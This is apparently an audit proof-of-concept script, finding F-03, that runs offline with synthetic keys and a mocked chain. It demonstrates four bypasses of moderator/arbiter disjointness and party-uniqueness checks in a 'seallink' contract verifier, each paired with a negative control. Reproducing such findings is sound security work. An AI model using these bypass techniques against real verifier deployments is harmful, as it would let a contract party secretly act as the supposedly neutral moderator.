#!/usr/bin/env python3
"""PoC for F-03 [BLOCKER, Class I — H4-01 (S4-01, S4-02, S4-03)]:
Complete Bypass of Contract Neutral Arbiter/Moderator Key Disjointness & Party Uniqueness:
  (A) S4-02a: _owner_policy_xonly_pks (tools/seallink_verifier.py:15364-15371) ignores
      kind == "branch" owner_policy (both_of_2/either_of_2/arbiter_or_both), admitting a
      contract party's own owner_policy key as neutral moderator_key / arbiter_signing_policy.
  (B) S4-02b: _check_name_pin_actor (15384-15385) silently fails OPEN (`return None`) on
      ANY resolve_name error (missing/expired/rotated NameRecord), bypassing cleartext
      link.grant and dormant {"p": H} checks so a party's own link.grant acts as moderator/arbiter.
  (C) S4-01: Historical/replaced/vacated/0x0f-removed/pre-emancipation ward guardians are
      absent from verify_origin_and_status()["slots"] (15422-15433, 8414-8424), completely
      bypassing arbiter/moderator disjointness.
  (D) S4-03: _party_identity_key (16653-16662) returns "ward:<oid>" before "name:<n>:<r>",
      letting a ward + autonomous party share the same (name, registration) in
      verify_contract_assents; and verify_verdict / verify_termination NEVER check party
      identity uniqueness at all (admitting duplicate-(name,registration) self-contracts).

Runs strictly offline with strict Draft 2020-12 JSON Schema validation enabled.
"""
from __future__ import annotations

import copy
import pathlib
import sys

ROOT = pathlib.Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def mk_key(label: str) -> dict:
    sk = sl.deterministic_privkey(label)
    pk33 = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    op = {"kind": "key", "pk": pk33}
    spk = sl.compile_script_policy(op)[0].hex()
    return {"sk": sk, "pk33": pk33, "xonly": xonly, "owner_pol": op, "spk": spk}


def mk_sw_in(prev_txid: str, prev_vout: int, pk33: str, spk: str, extra_w=None) -> dict:
    w = extra_w if extra_w is not None else ["30440220" + "11" * 32 + "0220" + "22" * 32 + "01", pk33]
    return {
        "prev_txid": prev_txid,
        "prev_vout": prev_vout,
        "script_sig_hex": "",
        "sequence": 0xFFFFFFFF,
        "witness": w,
        "prevout_script_pubkey_hex": spk,
    }


def main() -> None:
    k_oa = mk_key("f03-oa")
    k_ob = mk_key("f03-ob")
    k_pa = mk_key("f03-pa")
    k_pb = mk_key("f03-pb")
    k_ob_own = mk_key("f03-pb-own")
    k_cs1 = mk_key("f03-cs1")
    k_cs2 = mk_key("f03-cs2")
    k_mod = mk_key("f03-mod-grant")

    # Keys for emancipated ward + historical guardian (Exploit C + D)
    k_reg_own = mk_key("f03-reg-own")
    k_reg_cred = mk_key("f03-reg-cred")
    k_subj = mk_key("f03-subj")
    k_stat = mk_key("f03-stat")
    k_stat2 = mk_key("f03-stat2")
    k_bind = mk_key("f03-bind")
    k_disp = mk_key("f03-disp")
    k_arb = mk_key("f03-arb")
    k_chal = mk_key("f03-chal")
    k_w_old = mk_key("f03-ward-old")
    k_w_adult = mk_key("f03-ward-adult")
    k_w_adult_g = mk_key("f03-ward-adult-g")
    k_g1_own = mk_key("f03-g1-own")
    k_g1_g = mk_key("f03-g1-grant")  # Historical pre-emancipation guardian link.grant!

    reg_issuer_tx = h32("f03-reg-iss")
    v = sv.Tier1Verifier(
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
        trusted_origin_issuer_pins=[
            {"name": "id/registrar", "registration": {"txid": reg_issuer_tx, "vout": 0}, "valid_from_height": 90}
        ],
    )
    assert v.enforce_schemas is True and v.require_jsonschema is True

    net = v.pinned_network
    genesis = v.pinned_genesis
    now = 1770000000

    branch_owner_pol = {
        "kind": "branch",
        "template": "both_of_2",
        "keys": {"a": min(k_oa["pk33"], k_ob["pk33"]), "b": max(k_oa["pk33"], k_ob["pk33"])},
    }
    branch_spk = sl.compile_script_policy(branch_owner_pol)[0].hex()
    cseal_pol = {"kind": "multisig", "m": 2, "pks": sorted([k_cs1["pk33"], k_cs2["pk33"]])}
    rules_sha = h32("f03-rules")

    blocks = {}
    btimes = {}
    for h in range(95, 130):
        blocks[h32(f"f03-b{h}")] = h
        btimes[str(h)] = now - (130 - h) * 600

    def bh(h: int) -> str:
        return h32(f"f03-b{h}")

    fund_tx = h32("f03-fund")
    reg_a_tx = h32("f03-rega")
    reg_b_tx = h32("f03-regb")
    cseal_tx = h32("f03-cseal")
    verd_tx = h32("f03-verd")

    pin_a = {"name": "id/alice", "registration": {"txid": reg_a_tx, "vout": 0}, "owner_policy": branch_owner_pol}
    pin_b = {"name": "id/bob", "registration": {"txid": reg_b_tx, "vout": 0}, "owner_policy": k_ob_own["owner_pol"]}

    def mk_verdict(cid: str, sk: bytes) -> dict:
        return sl.sign_envelope(
            {
                "type": "seallink-verdict/1",
                "network": net,
                "genesis": genesis,
                "grant_id": h32("f03-gid"),
                "contract_id": cid,
                "rules_sha256": rules_sha,
                "violated_rule": "rule-1",
                "request_salted_sha256": h32("f03-req"),
                "response_salted_sha256": h32("f03-resp"),
                "ordinal": 1,
                "tip_height": 105,
            },
            [sk],
        )

    def mk_basic_chain(verd_env: dict, bob_grant_xonly: str, omit_bob: bool = False) -> sv.ChainView:
        val_a = sl.jcs_encode({"link": {"grant": k_pa["xonly"]}})
        val_b = sl.jcs_encode({"link": {"grant": bob_grant_xonly}})
        out_a = sl.encode_name_output(
            "NAME_FIRSTUPDATE", bytes.fromhex(branch_spk), name=b"id/alice", rand=b"\x11" * 20, value=val_a
        ).hex()
        out_b = sl.encode_name_output(
            "NAME_FIRSTUPDATE", bytes.fromhex(k_ob_own["spk"]), name=b"id/bob", rand=b"\x22" * 20, value=val_b
        ).hex()
        op03 = sl.encode_opreturn(0x03, sl.signing_digest(verd_env["payload"]).hex()).hex()
        names = {
            "id/alice": {
                "name": "id/alice",
                "registration": {"txid": reg_a_tx, "vout": 0},
                "registration_height": 100,
                "updates": [
                    {
                        "op": "NAME_FIRSTUPDATE",
                        "txid": reg_a_tx,
                        "vout": 0,
                        "confirmed_height": 100,
                        "block_hash": bh(100),
                        "output_script_hex": out_a,
                        "owner_policy": branch_owner_pol,
                        "firstupdate_self_funded": True,
                    }
                ],
            }
        }
        if not omit_bob:
            names["id/bob"] = {
                "name": "id/bob",
                "registration": {"txid": reg_b_tx, "vout": 0},
                "registration_height": 100,
                "updates": [
                    {
                        "op": "NAME_FIRSTUPDATE",
                        "txid": reg_b_tx,
                        "vout": 0,
                        "confirmed_height": 100,
                        "block_hash": bh(100),
                        "output_script_hex": out_b,
                        "owner_policy": k_ob_own["owner_pol"],
                        "firstupdate_self_funded": True,
                    }
                ],
            }
        return sv.ChainView(
            {
                "network": net,
                "genesis": genesis,
                "tip_height": 115,
                "tip_hash": bh(115),
                "tip_header_time": now - 60,
                "tip_first_sight": now - 60,
                "tip_median_time_past": now - 120,
                "now": now,
                "clock_watermark": now,
                "in_ibd": False,
                "txindex": True,
                "node_reachable": True,
                "best_header_height": 115,
                "comparison_peers": [{"healthy": True, "height": 115, "hash_at_tip": bh(115)}],
                "observation_bracket": {
                    "consistent": True,
                    "start": {"height": 115, "hash": bh(115)},
                    "end": {"height": 115, "hash": bh(115)},
                },
                "credible_utc_interval": [now - 10, now + 10],
                "blocks": blocks,
                "block_times": btimes,
                "txs": {
                    fund_tx: {
                        "txid": fund_tx,
                        "confirmed_height": 100,
                        "block_hash": bh(100),
                        "inputs": [],
                        "outputs": {"0": {"script_pubkey_hex": k_ob_own["spk"], "value_sat": 10000}},
                    },
                    verd_tx: {
                        "txid": verd_tx,
                        "confirmed_height": 105,
                        "block_hash": bh(105),
                        "inputs": [mk_sw_in(fund_tx, 0, k_ob_own["pk33"], k_ob_own["spk"])],
                        "outputs": {"0": {"script_pubkey_hex": op03, "value_sat": 0}},
                        "opreturn_hex": op03,
                    },
                },
                "names": names,
            }
        )

    # --- EXPLOIT A (S4-02a): Party A branch owner_policy key (k_oa) reused as neutral moderator_key!
    c_branch = {
        "type": "seallink-contract/1",
        "network": net,
        "genesis": genesis,
        "profile": "seallink/agent-v1",
        "contract_salt": h32("f03-cs1"),
        "parties": [
            {"party_id": "p1", "role": "buyer", "name_pin": pin_a, "signing_policy": {"m": 1, "pks": [k_pa["xonly"]]}},
            {"party_id": "p2", "role": "seller", "name_pin": pin_b, "signing_policy": {"m": 1, "pks": [k_pb["xonly"]]}},
        ],
        "clause_commitments": [h32("f03-cl0")],
        "seal": {"txid": cseal_tx, "vout": 0, "script_policy": cseal_pol},
        "moderation": {"rules_sha256": rules_sha, "moderator_key": k_oa["xonly"], "moderator_kind": "person"},
        "window": {"not_before_height": 100, "not_after_height": 1000},
    }
    v_br = mk_verdict(sl.object_id(c_branch), k_oa["sk"])
    r_br = v.verify_verdict(v_br, c_branch, mk_basic_chain(v_br, k_pb["xonly"]), anchor_txid=verd_tx)
    assert r_br.verdict == "ADMIT", f"Exploit A failed: {r_br}"

    # NEGATIVE CONTROL A: Same collision with single-key owner_policy {"kind":"key","pk":k_oa} refuses WIRE_SIGNATURE!
    c_neg_a = copy.deepcopy(c_branch)
    c_neg_a["parties"][0]["name_pin"]["owner_policy"] = k_oa["owner_pol"]
    v_neg_a = mk_verdict(sl.object_id(c_neg_a), k_oa["sk"])
    r_neg_a = v.verify_verdict(v_neg_a, c_neg_a, mk_basic_chain(v_neg_a, k_pb["xonly"]), anchor_txid=verd_tx)
    assert r_neg_a.verdict == "REFUSE" and r_neg_a.refusal_code == "WIRE_SIGNATURE", r_neg_a

    # --- EXPLOIT B (S4-02b): Party B's link.grant == moderator_key, but omitting id/bob from ChainView FAILS OPEN!
    c_fo = copy.deepcopy(c_neg_a)
    c_fo["parties"][0]["name_pin"]["owner_policy"] = k_ob["owner_pol"]
    c_fo["moderation"]["moderator_key"] = k_mod["xonly"]
    v_fo = mk_verdict(sl.object_id(c_fo), k_mod["sk"])
    # NEGATIVE CONTROL B: When id/bob IS in ChainView, link.grant == moderator_key refuses WIRE_SIGNATURE!
    r_neg_b = v.verify_verdict(v_fo, c_fo, mk_basic_chain(v_fo, k_mod["xonly"], omit_bob=False), anchor_txid=verd_tx)
    assert r_neg_b.verdict == "REFUSE" and r_neg_b.refusal_code == "WIRE_SIGNATURE", r_neg_b
    # EXPLOIT B: Omit id/bob (or expire/rotate owner_policy) -> _check_name_pin_actor returns None -> ADMIT!
    r_exp_b = v.verify_verdict(v_fo, c_fo, mk_basic_chain(v_fo, k_mod["xonly"], omit_bob=True), anchor_txid=verd_tx)
    assert r_exp_b.verdict == "ADMIT", f"Exploit B failed: {r_exp_b}"

    # --- EXPLOIT D1 (S4-03 in verify_verdict): Self-contract where BOTH parties share (name, registration) pin_b!
    c_self = copy.deepcopy(c_fo)
    c_self["parties"][0]["name_pin"] = copy.deepcopy(pin_b)
    v_self = mk_verdict(sl.object_id(c_self), k_mod["sk"])
    r_self = v.verify_verdict(v_self, c_self, mk_basic_chain(v_self, k_pb["xonly"]), anchor_txid=verd_tx)
    assert r_self.verdict == "ADMIT", f"Exploit D1 failed: {r_self}"
    # NEGATIVE CONTROL D1: verify_contract_assents catches duplicate autonomous (name, registration)!
    assert v._party_identity_key(c_self["parties"][0]) == v._party_identity_key(c_self["parties"][1])

    # --- EXPLOIT D2 (S4-03 in _party_identity_key / verify_contract_assents):
    #     Ward party + autonomous party with IDENTICAL (name, registration) produce DISTINCT keys!
    p_ward = {"party_id": "p1", "role": "ward", "ward_origin_id": h32("oid"), "name_pin": copy.deepcopy(pin_b)}
    p_auto = {"party_id": "p2", "role": "counterparty", "name_pin": copy.deepcopy(pin_b), "signing_policy": {"m": 1, "pks": [k_pb["xonly"]]}}
    assert v._party_identity_key(p_ward) != v._party_identity_key(p_auto), "S4-03 ward+auto bypass!"

    # --- EXPLOIT C (S4-01): Emancipated ward's pre-emancipation guardian (k_g1_g) acts as contract moderator_key!
    stat_tx = h32("f03-stat-tx")
    bind_tx = h32("f03-bind-tx")
    rec_tx = h32("f03-rec-tx")
    rost_tx = h32("f03-rost-tx")
    vac_tx = h32("f03-vac-tx")
    orig_anc_tx = h32("f03-orig-anc")
    bind_0c_tx = h32("f03-bind-0c")
    cap_tx = h32("f03-cap-tx")
    w_fu_tx = h32("f03-w-fu")
    w_u2_tx = h32("f03-w-u2")
    w_u3_tx = h32("f03-w-u3")
    g1_fu_tx = h32("f03-g1-fu")

    da_pol = {
        "kind": "branch",
        "template": "both_of_2",
        "keys": {"a": min(k_disp["pk33"], k_arb["pk33"]), "b": max(k_disp["pk33"], k_arb["pk33"])},
    }
    da_spk_hex = sl.compile_script_policy(da_pol)[0].hex()
    g1_pin = {"name": "id/guardian1", "registration": {"txid": g1_fu_tx, "vout": 0}, "owner_policy": k_g1_own["owner_pol"]}
    g1_salt = h32("f03-g1-salt")
    g1_comm = sl.clause_commit(g1_salt, g1_pin)
    maj_salt = h32("f03-maj-salt")
    maj_t = now - 50000
    maj_comm = sl.clause_commit(maj_salt, {"majority_unix": maj_t})

    w_orig_p = {
        "type": "seallink-origin/1",
        "network": net,
        "genesis": genesis,
        "origin_class": "person",
        "issuer": {
            "name": "id/registrar",
            "registration": {"txid": reg_issuer_tx, "vout": 0},
            "owner_policy": k_reg_own["owner_pol"],
            "role_policy": {"m": 1, "pks": [k_reg_cred["xonly"]]},
        },
        "request_sha256": h32("f03-wreq"),
        "subject_initial_key": k_subj["xonly"],
        "binding_seal": {"txid": bind_tx, "vout": 0, "script_policy": k_bind["owner_pol"]},
        "status_seal": {"txid": stat_tx, "vout": 0, "script_policy": k_stat["owner_pol"]},
        "claims": {
            "intended_name": "id/ward",
            "intended_owner_policy": k_w_old["owner_pol"],
            "majority_commitment": maj_comm,
        },
        "guardian_policy": {
            "revision": 1,
            "revision_size": 1,
            "disposer_pk": k_disp["pk33"],
            "arbiter_pk": k_arb["pk33"],
            "challenger_pk": k_chal["pk33"],
            "roster_seal": {"txid": rost_tx, "vout": 0, "script_policy": da_pol},
            "appointment_delay_blocks": 10,
            "quorums": {
                "routine_read": {"num": 1, "den": 1, "min": 1},
                "effect_grant": {"num": 1, "den": 1, "min": 1},
                "contract_assent": {"num": 1, "den": 1, "min": 1},
                "custody_change": {"num": 1, "den": 1, "min": 1},
            },
            "slots": [{"slot": 1, "initial_guardian_commitment": g1_comm, "vacant_utxo": {"txid": vac_tx, "vout": 0}}],
        },
        "name_recovery": {
            "mode": "dual_party_delayed",
            "delay_blocks": 144,
            "disposer_pk": k_disp["pk33"],
            "arbiter_pk": k_arb["pk33"],
            "recovery_seal": {"txid": rec_tx, "vout": 0, "script_policy": da_pol},
        },
    }
    w_orig_env = sl.sign_envelope(w_orig_p, [k_reg_cred["sk"]])
    w_oid = sl.object_id(w_orig_p)
    w_bind_p = {
        "type": "seallink-name-binding/1",
        "network": net,
        "genesis": genesis,
        "origin_id": w_oid,
        "seq": 1,
        "binding_mode": "initial",
        "name": "id/ward",
        "registration": {"txid": w_fu_tx, "vout": 0},
        "owner_policy": k_w_old["owner_pol"],
    }
    w_bind_id = sl.object_id(w_bind_p)
    cap_p = {
        "type": "seallink-capacity/1",
        "network": net,
        "genesis": genesis,
        "origin_id": w_oid,
        "issuer": w_orig_p["issuer"],
        "status_prev_outpoint": {"txid": stat_tx, "vout": 0},
        "next_status_vout": 1,
        "next_status_policy": k_stat2["owner_pol"],
        "subject_new_owner_policy": k_w_adult["owner_pol"],
        "basis_sha256": h32("f03-cap-basis"),
        "issued_at": now - 10000,
    }
    cap_env = sl.sign_envelope(cap_p, [k_reg_cred["sk"]])

    op_09_w = sl.encode_opreturn(0x09, sl.content_addr(w_orig_env)).hex()
    op_0c_w = sl.encode_opreturn(0x0C, w_bind_id, reg_txid_hex=w_fu_tx, reg_vout=0).hex()
    op_0a_w = sl.encode_opreturn(0x09, sl.content_addr(cap_env)).hex()

    # Contract between emancipated ward (ward_origin_id=w_oid) and Bob, with moderator_key = k_g1_g (ward's historical guardian!)
    c_ward = {
        "type": "seallink-contract/1",
        "network": net,
        "genesis": genesis,
        "profile": "seallink/agent-v1",
        "contract_salt": h32("f03-csw"),
        "parties": [
            {
                "party_id": "p1",
                "role": "client",
                "ward_origin_id": w_oid,
                "name_pin": {"name": "id/ward", "registration": {"txid": w_fu_tx, "vout": 0}, "owner_policy": k_w_old["owner_pol"]},
            },
            {"party_id": "p2", "role": "seller", "name_pin": pin_b, "signing_policy": {"m": 1, "pks": [k_pb["xonly"]]}},
        ],
        "clause_commitments": [h32("f03-clw")],
        "seal": {"txid": cseal_tx, "vout": 0, "script_policy": cseal_pol},
        "moderation": {"rules_sha256": rules_sha, "moderator_key": k_g1_g["xonly"], "moderator_kind": "person"},
        "window": {"not_before_height": 100, "not_after_height": 1000},
    }
    v_ward = mk_verdict(sl.object_id(c_ward), k_g1_g["sk"])
    op03_w = sl.encode_opreturn(0x03, sl.signing_digest(v_ward["payload"]).hex()).hex()

    out_reg = sl.encode_name_output(
        "NAME_FIRSTUPDATE",
        bytes.fromhex(k_reg_own["spk"]),
        name=b"id/registrar",
        rand=b"\x01" * 20,
        value=sl.jcs_encode({"link": {"cred": k_reg_cred["xonly"]}}),
    ).hex()
    out_w_fu = sl.encode_name_output(
        "NAME_FIRSTUPDATE",
        bytes.fromhex(k_w_old["spk"]),
        name=b"id/ward",
        rand=b"\x02" * 20,
        value=sl.jcs_encode({"link": {"origin": w_oid}}),
    ).hex()
    out_w_u2 = sl.encode_name_output(
        "NAME_UPDATE",
        bytes.fromhex(k_w_adult["spk"]),
        name=b"id/ward",
        value=sl.jcs_encode({"link": {"origin": w_oid, "grant": k_w_adult_g["xonly"]}}),
    ).hex()
    out_g1 = sl.encode_name_output(
        "NAME_FIRSTUPDATE",
        bytes.fromhex(k_g1_own["spk"]),
        name=b"id/guardian1",
        rand=b"\x03" * 20,
        value=sl.jcs_encode({"link": {"grant": k_g1_g["xonly"]}}),
    ).hex()
    out_b = sl.encode_name_output(
        "NAME_FIRSTUPDATE",
        bytes.fromhex(k_ob_own["spk"]),
        name=b"id/bob",
        rand=b"\x22" * 20,
        value=sl.jcs_encode({"link": {"grant": k_pb["xonly"]}}),
    ).hex()

    ch_w = sv.ChainView(
        {
            "network": net,
            "genesis": genesis,
            "tip_height": 115,
            "tip_hash": bh(115),
            "tip_header_time": now - 60,
            "tip_first_sight": now - 60,
            "tip_median_time_past": now - 120,
            "now": now,
            "clock_watermark": now,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "best_header_height": 115,
            "comparison_peers": [{"healthy": True, "height": 115, "hash_at_tip": bh(115)}],
            "observation_bracket": {
                "consistent": True,
                "start": {"height": 115, "hash": bh(115)},
                "end": {"height": 115, "hash": bh(115)},
            },
            "credible_utc_interval": [now - 10, now + 10],
            "blocks": blocks,
            "block_times": btimes,
            "txs": {
                fund_tx: {
                    "txid": fund_tx,
                    "confirmed_height": 95,
                    "block_hash": bh(95),
                    "inputs": [],
                    "outputs": {
                        "0": {"script_pubkey_hex": k_stat["spk"], "value_sat": 10000},
                        "1": {"script_pubkey_hex": k_bind["spk"], "value_sat": 10000},
                        "2": {"script_pubkey_hex": k_disp["spk"], "value_sat": 10000},
                        "3": {"script_pubkey_hex": k_reg_own["spk"], "value_sat": 10000},
                        "4": {"script_pubkey_hex": k_ob_own["spk"], "value_sat": 10000},
                    },
                },
                stat_tx: {
                    "txid": stat_tx,
                    "confirmed_height": 100,
                    "block_hash": bh(100),
                    "inputs": [mk_sw_in(fund_tx, 0, k_stat["pk33"], k_stat["spk"])],
                    "outputs": {"0": {"script_pubkey_hex": k_stat["spk"], "value_sat": 1000, "spent_by_txid": cap_tx}},
                },
                bind_tx: {
                    "txid": bind_tx,
                    "confirmed_height": 100,
                    "block_hash": bh(100),
                    "inputs": [mk_sw_in(fund_tx, 1, k_bind["pk33"], k_bind["spk"])],
                    "outputs": {"0": {"script_pubkey_hex": k_bind["spk"], "value_sat": 1000, "spent_by_txid": bind_0c_tx}},
                },
                rec_tx: {
                    "txid": rec_tx,
                    "confirmed_height": 100,
                    "block_hash": bh(100),
                    "inputs": [mk_sw_in(fund_tx, 2, k_disp["pk33"], k_disp["spk"])],
                    "outputs": {"0": {"script_pubkey_hex": da_spk_hex, "value_sat": 1000}},
                },
                rost_tx: {
                    "txid": rost_tx,
                    "confirmed_height": 100,
                    "block_hash": bh(100),
                    "inputs": [mk_sw_in(fund_tx, 2, k_disp["pk33"], k_disp["spk"])],
                    "outputs": {"0": {"script_pubkey_hex": da_spk_hex, "value_sat": 1000}},
                },
                vac_tx: {
                    "txid": vac_tx,
                    "confirmed_height": 100,
                    "block_hash": bh(100),
                    "inputs": [mk_sw_in(fund_tx, 2, k_disp["pk33"], k_disp["spk"])],
                    "outputs": {"0": {"script_pubkey_hex": da_spk_hex, "value_sat": 1000}},
                },
                orig_anc_tx: {
                    "txid": orig_anc_tx,
                    "confirmed_height": 101,
                    "block_hash": bh(101),
                    "inputs": [mk_sw_in(fund_tx, 3, k_reg_own["pk33"], k_reg_own["spk"])],
                    "outputs": {"0": {"script_pubkey_hex": op_09_w, "value_sat": 0}},
                    "opreturn_hex": op_09_w,
                },
                bind_0c_tx: {
                    "txid": bind_0c_tx,
                    "confirmed_height": 103,
                    "block_hash": bh(103),
                    "inputs": [mk_sw_in(bind_tx, 0, k_bind["pk33"], k_bind["spk"])],
                    "outputs": {"0": {"script_pubkey_hex": op_0c_w, "value_sat": 0}},
                    "opreturn_hex": op_0c_w,
                },
                cap_tx: {
                    "txid": cap_tx,
                    "confirmed_height": 106,
                    "block_hash": bh(106),
                    "inputs": [mk_sw_in(stat_tx, 0, k_stat["pk33"], k_stat["spk"])],
                    "outputs": {
                        "0": {"script_pubkey_hex": op_0a_w, "value_sat": 0},
                        "1": {"script_pubkey_hex": k_stat2["spk"], "value_sat": 1000},
                    },
                    "opreturn_hex": op_0a_w,
                },
                verd_tx: {
                    "txid": verd_tx,
                    "confirmed_height": 108,
                    "block_hash": bh(108),
                    "inputs": [mk_sw_in(fund_tx, 4, k_ob_own["pk33"], k_ob_own["spk"])],
                    "outputs": {"0": {"script_pubkey_hex": op03_w, "value_sat": 0}},
                    "opreturn_hex": op03_w,
                },
            },
            "names": {
                "id/registrar": {
                    "name": "id/registrar",
                    "registration": {"txid": reg_issuer_tx, "vout": 0},
                    "registration_height": 96,
                    "updates": [
                        {
                            "op": "NAME_FIRSTUPDATE",
                            "txid": reg_issuer_tx,
                            "vout": 0,
                            "confirmed_height": 96,
                            "block_hash": bh(96),
                            "output_script_hex": out_reg,
                            "owner_policy": k_reg_own["owner_pol"],
                            "firstupdate_self_funded": True,
                        }
                    ],
                },
                "id/ward": {
                    "name": "id/ward",
                    "registration": {"txid": w_fu_tx, "vout": 0},
                    "registration_height": 102,
                    "updates": [
                        {
                            "op": "NAME_FIRSTUPDATE",
                            "txid": w_fu_tx,
                            "vout": 0,
                            "confirmed_height": 102,
                            "block_hash": bh(102),
                            "output_script_hex": out_w_fu,
                            "owner_policy": k_w_old["owner_pol"],
                            "firstupdate_self_funded": True,
                        },
                        {
                            "op": "NAME_UPDATE",
                            "txid": w_u2_tx,
                            "vout": 0,
                            "confirmed_height": 107,
                            "block_hash": bh(107),
                            "output_script_hex": out_w_u2,
                            "owner_policy": k_w_adult["owner_pol"],
                            "prev_input": {
                                "txid": w_fu_tx,
                                "vout": 0,
                                "sighash_bytes": [1],
                                "witness_policy": k_w_old["owner_pol"],
                            },
                        },
                        {
                            "op": "NAME_UPDATE",
                            "txid": w_u3_tx,
                            "vout": 0,
                            "confirmed_height": 108,
                            "block_hash": bh(108),
                            "output_script_hex": out_w_u2,
                            "owner_policy": k_w_adult["owner_pol"],
                            "prev_input": {
                                "txid": w_u2_tx,
                                "vout": 0,
                                "sighash_bytes": [1],
                                "witness_policy": k_w_adult["owner_pol"],
                            },
                        },
                    ],
                },
                "id/guardian1": {
                    "name": "id/guardian1",
                    "registration": {"txid": g1_fu_tx, "vout": 0},
                    "registration_height": 97,
                    "updates": [
                        {
                            "op": "NAME_FIRSTUPDATE",
                            "txid": g1_fu_tx,
                            "vout": 0,
                            "confirmed_height": 97,
                            "block_hash": bh(97),
                            "output_script_hex": out_g1,
                            "owner_policy": k_g1_own["owner_pol"],
                            "firstupdate_self_funded": True,
                        }
                    ],
                },
                "id/bob": {
                    "name": "id/bob",
                    "registration": {"txid": reg_b_tx, "vout": 0},
                    "registration_height": 100,
                    "updates": [
                        {
                            "op": "NAME_FIRSTUPDATE",
                            "txid": reg_b_tx,
                            "vout": 0,
                            "confirmed_height": 100,
                            "block_hash": bh(100),
                            "output_script_hex": out_b,
                            "owner_policy": k_ob_own["owner_pol"],
                            "firstupdate_self_funded": True,
                        }
                    ],
                },
            },
        }
    )
    w_ob = {
        "origin": w_orig_env,
        "origin_anchor_txid": orig_anc_tx,
        "name_binding": w_bind_p,
        "name_binding_txid": bind_0c_tx,
        "capacity_record": cap_env,
        "opened_majority_unix": maj_t,
        "majority_salt_hex": maj_salt,
    }
    # Confirm ward origin verifies cleanly as emancipated autonomous (with "slots" omitted!)
    wst_chk, werr_chk = v.verify_origin_and_status(w_ob, ch_w)
    assert werr_chk is None and wst_chk is not None and wst_chk["capacity"] == "autonomous", (wst_chk, werr_chk)
    assert "slots" not in wst_chk, "emancipated origin omits slots -> historical guardians dropped!"

    # EXPLOIT C: Pre-emancipation guardian k_g1_g acts as moderator_key on ward's contract -> ADMIT!
    r_ward_exp = v.verify_verdict(v_ward, c_ward, ch_w, anchor_txid=verd_tx, origin_bundles_by_oid={w_oid: w_ob})
    assert r_ward_exp.verdict == "ADMIT", f"Exploit C failed: {r_ward_exp}"

    # NEGATIVE CONTROL C: Omitting origin_bundle for ward party refuses ORIGIN_UNVERIFIED!
    r_ward_neg = v.verify_verdict(v_ward, c_ward, ch_w, anchor_txid=verd_tx)
    assert r_ward_neg.verdict == "REFUSE" and r_ward_neg.refusal_code == "ORIGIN_UNVERIFIED", r_ward_neg

    print("PASS F-03: Confirmed ALL 4 contract disjointness/uniqueness bypasses (branch owner_policy, fail-open resolve_name, historical/emancipated ward guardian, duplicate party identity) + negative controls.")


if __name__ == "__main__":
    main()
